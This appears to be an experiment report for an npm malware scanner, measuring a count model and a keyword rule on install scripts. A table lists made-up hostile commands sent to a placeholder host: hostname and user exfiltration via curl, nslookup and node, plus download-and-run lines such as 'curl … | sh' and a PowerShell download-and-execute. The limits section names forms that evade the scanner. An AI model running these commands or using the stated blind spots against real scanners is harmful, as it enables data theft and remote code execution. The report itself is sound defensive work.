# v19: install scripts, traced and counted

Stage 1 now follows what an install script starts (`--trace`) and judges the commands themselves by a count model
(`--script-model`). Spec with the limits, pushed before the first score (commit `c654211c`):
[`specs/stage1-install-tracing.md`](../../specs/stage1-install-tracing.md).

**Result, each part judged once against limits fixed beforehand:**

| Part | Must catch | Result | May flag | Result | |
|---|---|---|---|---|---|
| Count model of install commands | 183 of 207 | **185** (89.4%; 84.4–92.9%) | 18 of 1,302 benign | **7** (0.5%; 0.3–1.1%) | |
| | | | 1% of new benign packages | **2 of 333** (0.6%; 0.2–2.2%); 2 of the 159 with a new text | **passed** |
| Keyword rule on started files | 20 missed malware packages | **1 of 295** (0.3%; 0.1–1.9%) | 33 of 591 benign | **99** (16.8%; 14.0–20.0%) | **failed** |
| Files under any name | same verdict for `build.dat` as for `build.js` | same verdict, scores and matches | | | **passed** |

So by the spec, in known mode:

- the **count model is on** and has taken over the keyword rule's vote on install commands. The keywords stay in the report;
- **tracing is on**: started files are compared and counted whatever they are called, and commands in shell files and `npm run` scripts are judged;
- the **keyword rule on started files has no vote**. Its answer is reported (`install_trace.flagged`, with `votes: false`).

**The most important limit of this version: the count model does not recognise "download and run".** `curl -s http://… | sh` scores
−0.98 and is not flagged. The keyword rule flags it, but has no vote any more. See [What the model sees](#what-the-model-sees-and-what-it-does-not).

**Of the six harmless packages that started this version, one is flagged now**: the renamed copy of known malware. The other five, a started file that sends the
host name (two of them) and `curl … | sh` in three forms, are followed and shown in the report, but not flagged. The parts that would have flagged them failed
their test or lost their vote.

## Count model of install commands

| | Count model | Keyword rule | Either one |
|---|---|---|---|
| Missed malware packages with a script, caught | **185 of 207** | 173 | 190 |
| v15's benign scripts, flagged | **7 of 1,302** | 18 | 22 |
| New benign packages, flagged | **2 of 333** | 2 | 4 |

- 17 packages are caught by the model only, 5 by the keyword rule only. 7 of the 207 hold no command of their own, so neither can judge them.
- **It passed narrowly**: 185 where 183 were needed. v15 had 189 with the same method on whole scripts. This model reads only the commands that
  the scanner judges, without those that just start a file.
- **The 1% limit is met on packages, not on texts.** None of the 333 packages was counted, but 174 of them repeat the text of a script that was. Among
  the 159 with a text of their own the 2 flagged are **1.3%** (0.3–4.5%), which is above 1%. The spec counts packages, so the part passed.
- 66 of the 333 and 253 of the 1,302 hold no command of their own and could not be flagged. Without them it is 2 of 267 (0.7%; 0.2–2.7%) and 7 of 1,049
  (0.7%; 0.3–1.4%).
- Setting, chosen by v15's rule inside every part and for shipping alike: order 3, window 64 characters. The shipped limit is 0.0000: any window
  that looks more like malware than like harmless scripts is flagged.
- Shipped: 34,000 characters per side, 24,096 different runs, 85,489 bytes packed in `src/script_model_data.c`.

"Either one" was worked out afterwards and decides nothing. It would flag 22 of 1,302, more than the limit of 18.

### What the model sees and what it does not

Made-up commands, scored after the judged run ([`examples.json`](results/examples.json)). Above 0 is flagged:

| Command | Score | Model | Keyword rule |
|---|---|---|---|
| `curl http://example.invalid/$(whoami)/$(hostname)` | 1.03 | flags | flags |
| `/usr/bin/curl --data '@/etc/hostname' http://example.invalid` | 0.89 | flags | flags |
| `nslookup $(whoami).example.invalid` | 0.87 | flags | flags |
| `ping -c 1 $(hostname).example.invalid` | 0.28 | flags | – |
| `curl -s http://example.invalid/?h=$(hostname)` | 0.25 | flags | flags |
| `wget -q -O - http://example.invalid/x \| sh` | −0.44 | **–** | flags |
| `curl example.invalid/x \| bash` | −0.70 | – | – |
| `powershell -c "iwr http://example.invalid/x -OutFile x.exe; ./x.exe"` | −0.76 | **–** | flags |
| `curl -s http://example.invalid/x \| sh` | −0.98 | **–** | flags |
| `node -e "require('http').get('http://example.invalid/'+require('os').hostname())"` | −1.35 | **–** | flags |
| `echo Thank you for installing` | −1.36 | – | – |
| `prebuild-install \|\| node-gyp rebuild` | −3.40 | – | – |

The model knows commands that **send data about the computer away**, which is what most of the counted malware does. The reason for the gap is the
balance between the two sides, taken from v15: both sides must give the same number of characters, and there is little benign text, so every
malware script is cut to its first 19 characters. The model has seen how `curl` commands start, but never the `| sh` at their end.

This was found after the judged run, and the spec allows no change after a result. Two ways out are for the owner to decide: let the keyword rule vote as
well (more false alarms, see the table above), or count malware scripts whole. v15 tried the second as a side result: 193 of 207 and 8 of 1,302.
It needs a new version with its own limits.

## Keyword rule on started files

**It fails on the benign side**, and that alone decides. On the malware side it missed its limit too, but 87 of the 295 packages could not be
measured, and with them it might have reached 20.

- **Benign: 99 of 591** packages that only start a `.js` file are flagged, three times the limit. Downloading a program from a `postinstall` file is
  ordinary: `ffmpeg-static`, `ngrok` and `@scarf/scarf` are on the most-downloaded list and are flagged. Such a file uses the network and runs a
  command or reads the environment, which is all the rule looks for.
- **Malware: 1 of 295** (`buildkite-pipelines@9.9.9`). The stored copies of 287 of them start nothing at all: 154 packages have no install script, and
  for 87 the command that starts a `.js` file was left out when the references were built. Those 87 were not measured, see below.

The rest, reported separately as the spec asks. The rule and the model read what tracing finds; "today" is the keyword rule on the
command line alone:

| Benign scripts that … | Packages | Rule on started files | Count model on commands | Keyword rule on commands | Keyword rule today |
|---|---|---|---|---|---|
| start a `.js` file | 591 | 99 (16.8%; 14.0–20.0%) | 0 | 0 | 0 |
| run `node` on a name without its ending | 90 | 12 (13.3%; 7.8–21.9%) | 0 | 0 | 0 of 96 |
| start a shell file | 49 | 0 | **12 (24.5%; 14.6–38.1%)** | 9 (18.4%; 10.0–31.4%) | 0 of 53 |
| use `npm run` | 159 | not measured | 0 | 0 | 0 of 159 |

For `npm run` only the `package.json` was there, not the files that its scripts start.

**Shell files cost false alarms.** Their content counts as more commands, and an ordinary setup script of 50 lines gives a window of 64 characters many
chances. 12 of 49 such packages are now flagged, none on the most-downloaded list. They are rare: 53 of the 2,592 saved benign scripts start a
shell file (2%). The spec fixed no limit for them, so this changes no default, but it is worth knowing.

**What started things could not be read** and why is in [`started_benign.json`](results/started_benign.json). Mostly the package has no such file, because it is
made by a build step or belongs to a dependency. Such a line never flags.

## Both parts together

| | Before (v18) | As shipped (v19) | If the rule on started files voted too |
|---|---|---|---|
| Malware packages that distance misses, caught | 203 of 498 (40.8%; 36.5–45.1%) | **215 of 498** (43.2%; 38.9–47.6%) | 216 of 498 |
| Calibrate sample, own name hidden | 1,705 of 2,000 (85.3%; 83.6–86.7%) | **1,717 of 2,000** (85.9%; 84.3–87.3%) | 1,718 of 2,000 |

As shipped, 17 packages are gained and the 5 are lost that only the keyword rule catches. If the keyword rule kept its vote next to the model, it would be 1,722
of 2,000. All of it comes from the count model: the stored copies hold no started files that tracing could follow.

## The six test sets

Scored once, at the end, with the scanner that ships ([`test_sets.json`](results/test_sets.json)):

| | Before (v18) | Model only | Tracing only | As shipped (v19) | If the rule on started files voted too |
|---|---|---|---|---|---|
| Malware caught | 1,821 of 1,846 (98.6%) | 1,822 | 1,821 | **1,822 of 1,846** (98.7%; 98.1–99.1%) | 1,825 |
| … that shares nothing with the references | 642 of 662 (97.0%) | 643 | 642 | **643 of 662** (97.1%; 95.6–98.2%) | 645 |
| Benign flagged | 34 of 600 (5.7%) | 34 | 34 | **34 of 600** (5.7%; 4.1–7.8%) | 34 |

One package is gained (`namaframwork@1.0.0`) and none is lost. **One package of 1,846 is no evidence of a gain.** These sets had only 25 misses left, and
distance already finds nearly everything the new model does: on its own it flags 173 of the 1,846, the keyword rule 121. None of the 600 benign packages has an
install script, so no false alarm of the new parts can show up here.

The distances were not computed again. They come from v13's scan of all 2,446 packages, the checks without references were run on all of them, and the verdicts
were combined, as in v16 and v17. To check that, the gained package and 40 random ones were scanned in full against all references: every report is as combined.

## Cost

105 benign `.tgz` packages under 2 MB whose install script starts a `.js` file, so that tracing has work to do. One thread, one tiny reference, median of three
rounds ([`cost.json`](results/cost.json)):

| | Time per package | Peak memory |
|---|---|---|
| Both off | 139 ms | 52.1 MiB |
| Tracing | 142 ms | 52.4 MiB |
| Count model of install commands | 141 ms | 54.3 MiB |
| Both on | 141 ms | 54.2 MiB |

The rounds of one variant differ by up to 1.2 s in 105 packages (11 ms each), more than the variants differ from each other. So the cost is small, and this measurement cannot say
how small. A full scan spends far more on distances. The program grows from 1,050 KB to 1,218 KB on Linux and from 1,234 KB to 1,388 KB on Windows.

## Settled before the first score

This section was committed and pushed before any part was measured (commit `63ea7d87`). The limits themselves are in the spec.

### Count model of install scripts

- **What it reads:** the commands that the scanner judges, not the whole script. Commands that only start a JavaScript file, a shell file or a
  script of the `package.json` are left out, because their content is judged instead. Every ASCII character is a symbol, all other bytes share one: 129 symbols.
- **How it counts:** as v15 did. PPM with escape method C, blended; orders 3, 4 and 6; windows of 16, 64 and 256 characters; the larger side cut to
  the size of the smaller one, package by package; texts that both sides hold are not counted.
- **How the setting is chosen:** by v15's rule and code, from the counted parts only: the order and window that catch the most missed malware while
  at most 0.6% of the benign scripts score above the threshold.
- **Benign side:** v15's 1,302 scripts and a random half (seed 19) of the usable scripts among 100,000 npm names drawn at random (seed 20261226). Usable
  means that something is left after the line that npm adds itself, that it does more than start a `.js` file, and that v15 does not hold the package already. The other half
  is only scored, by the model as it ships.
- **Five parts:** v15's, unchanged. A new package goes to the part that holds its name or text, otherwise to a random one.
- **Judged:** malware caught of the 207 and benign flagged of the 1,302 in the five parts; false alarms on the half that was never counted, with the shipped model.

### Keyword rule on started files

- **What it reads:** the whole file that a command starts, the payloads decoded from it and every local file it loads, at most three steps from the
  install script, as one set of keywords, judged by the JavaScript setting of the rule as it is in v5.
- **Benign side:** the 591 of the 620 packages that are at most 20 MB. The other 29 cannot be measured, so the limit is held to the same share: at most 33 of 591.
- **Malware side:** the calibrate packages that distance (own name hidden), the keyword rule on commands and the JavaScript count model all miss: 295. A package counts
  as caught when the rule on started files flags it.
- **What cannot be measured:** 87 of the 295 only start a `.js` file, and the stored copies lack that command. Their original archives are all in the
  DataDog dataset. The spec allows downloads from the three sources in `experiments/v9/providers.md`, and DataDog is not one of them, so they were not
  fetched. The others are measured on their stored copies, which can only lose catches, never add any.

### Files under any name

`tests/trace_install_test/` holds a copy of a reference as `build.js` and as `build.dat`. Both must get the same verdict, scores and matches.

## Data

| | |
|---|---|
| Names drawn | 100,000 of the 4,777,506 names on npm, seed 20261226; 307 were already known malware, references or test packages and were not looked up. The list of all names had to be read for that |
| Looked up | 99,693: 97,872 have no install script, 1,207 were kept, the rest is deprecated, too new or gone ([`summary_random.json`](results/summary_random.json)) |
| Usable | 667 with a command of their own: 334 counted, 333 only measured ([`benign_scripts.csv`](results/benign_scripts.csv)). 349 only start a `.js` file, 168 hold only the line npm adds, 23 were in v15's set |
| Benign packages | 591 of the 620 that start a `.js` file ([`fetch_starters.json`](results/fetch_starters.json); 29 are over 20 MB) and 139 of the 145 that start a shell file or run `node` on another name (6 over 20 MB). Another 4 would have gone over the approved 145 |

No code of any package was run. The malware is read as text on the server.

## Fixed after the measurement

An independent review went over the finished change six times. The first round found 12 faults and 9 smaller ones, the next four found more, partly in the fixes
themselves, and the last one found nothing open. All of it was fixed after the parts had been measured, so the scanner that ships is not the program that was
measured. That is allowed only if the fixes change no measured number, so both programs were compared on everything that was measured, without scoring anything
again ([`compare_fixes.py`](scripts/compare_fixes.py), [`after_review.json`](results/after_review.json)):

- **3,804 of the 3,805 judged texts are the same, byte for byte**: 1,836 malware scripts, 1,636 counted benign ones and the 333 new ones. The one that differs
  is `start /min node background.js` of the malware package `prajwal-remote-v1@1.0.1`. The scanner now sees that it only starts a file and leaves it out. The
  package is not one of the 207, but its first 19 characters are in the counts. The model was not counted again, because that would be a change after the result.
- **All 1,184 reports give the same verdicts.** 1,172 are the same in every field. The other 12 differ only in the lines about scripts and what could not be read.

What was fixed:

- **Small packages could stall a scan for minutes or fill the memory**: many spellings of one name, one large `package.json` named by many commands, `npm exec`
  inside `npm exec`, and here-documents without an end.
- **Commands could hide**: behind a `#` on Windows, a zero byte in a shell file, a quote without a partner, `&>`, `^` at the end of a line, or a harmless
  file whose name differs from the real one only in capital letters or its ending.
- **Wrong places**: `npm run` in another folder followed the script of the wrong `package.json`, `cd` in parentheses was never undone, and a folder and its
  `.tgz` could differ when a `main` lies in `node_modules`.

Each of these is a test now.

## How it was checked

On the scanner that ships, on the server and on Windows ([`checks.sh`](scripts/checks.sh), [`older_tests.sh`](scripts/older_tests.sh)):

| | |
|---|---|
| Six harmless cases of the spec | tests in `tests/trace_install_test/`. As the scanner ships, a renamed copy of a reference is flagged. The file that sends the host name, also when it is only loaded, is reported without a vote. `curl … \| sh`, in a shell file, behind `npm run` and without `https://`, is found but not flagged, because the model does not know it |
| Tracing | 64 packages, each as a folder and as a `.tgz`, and one more as `.tgz` only, with every combination of the two switches: all as expected, folder and `.tgz` give the same reports |
| Reader of commands | 47 texts, each with the commands it starts and the text that is judged |
| Hostile packages | 19 packages made to keep the scanner busy: at most 4.6 s and 59 MiB each |
| Random input | 2 × 40,000 packages of random pieces of commands under AddressSanitizer and UBSan, 3,000 damaged archives: nothing found |
| Real packages | 113 reports each under ASan with UBSan and under ThreadSanitizer: nothing found |
| Both switches off | the same reports as v18 apart from `seconds`: 60 packages against all references ([`off60.json`](results/off60.json)) and 61 `.tgz` files with an install script |
| Older tests | all pass. In the round where everything ran at the same time, `clean_js_check` exceeded one time limit under the sanitizers; on its own it passes. On Windows two test programs cannot be built, because they need a function that only Linux has |
| Windows app | builds; its tests pass, among them ten that compare pictures of the window |
| Review | one independent review against the spec, six rounds, nothing open |

A sanitizer is a build of the program that stops at a wrong memory access, at undefined behaviour or, for ThreadSanitizer, when two threads collide.

## Limits

- **"Download and run" is not recognised by the model** (above). An attacker who knows this can use it.
- The count model passed by two packages. On another sample it could fail: the lower end of its interval is 175 of 207.
- The 207 missed packages already judged v15. They are not a fresh sample.
- 87 malware packages that only start a `.js` file were not measured, because their original archives are only at a source that was not approved. This cannot
  change the verdict on the rule for started files, which fails on the benign side by itself.
- Tracing reads text and runs nothing. A file that is downloaded or built during the install, a name put together from variables and a program that is not
  JavaScript or shell show up as "cannot be read".
- Not followed, and not reported either: a command that JavaScript starts, as in `exec("node x")`; `powershell -EncodedCommand`; text sent to a shell or to
  node, as in `echo "…" | sh`; `for /f`; `yarn workspace x build`; what follows two here-documents that start on one line, when the second one holds an
  apostrophe; and in a batch file a command that `^` spreads over lines, past 32 words or 1,024 bytes, or one after a `rem=…^`. The text of such a command is still judged. The reader
  of commands is no full shell, so other rare forms can hide a command from it too.
- Reported as "the package has no such file" although Windows finds it: `scripts\install` for a file `scripts\install.cmd`, and
  `start /d lib node x` for a file `lib\x`.
- What only `cmd.exe` would run is followed when the file exists and passed over in silence when not, because most of it is plain text that only looks like a command.
- A shell file with a program packed behind its last line (`sh installer.run`) is read as text to its end, so the packed bytes are scored as commands too.
- An attacker can use up a limit on purpose, so that a later command is not followed. The report then says that there was more than a scan follows.
- A very large package takes long, because the time grows with the size of its shell files. Nothing stalls.
- A command found in a shell file or an `npm run` script can flag a package, but Stage 2 does not get to see it. The `chunks` of a report hold only
  the install scripts themselves, for example `sh setup.sh`. The command is in `script_model.text`.
- The six test sets cannot show the renaming trick, and none of their 600 benign packages has an install script.
- `calibrate` includes neither part.

## Reproduce

On the server, with the folders of v13 to v18 in place. Each long step runs in its own tmux session with a memory limit:

```bash
for what in random starters others; do bash experiments/v19/scripts/fetch.sh start $what; done
bash experiments/v19/scripts/build.sh corpus <bin> <folder liblzma is installed in>
for step in prepare write result; do bash experiments/v19/scripts/run_model.sh $step; done
for what in left malware benign; do bash experiments/v19/scripts/run_started.sh run $what; done
python3 experiments/v19/scripts/examples.py --out <file>
bash experiments/v19/scripts/checks.sh all
python3 experiments/v19/scripts/compare_fixes.py --before <bin of commit a67855c2> --out <file>
bash experiments/v19/scripts/run_started.sh run sets
```

`write` puts the counts into `src/script_model_data.c`. `off` and `off_tgz` need v18's scanner.
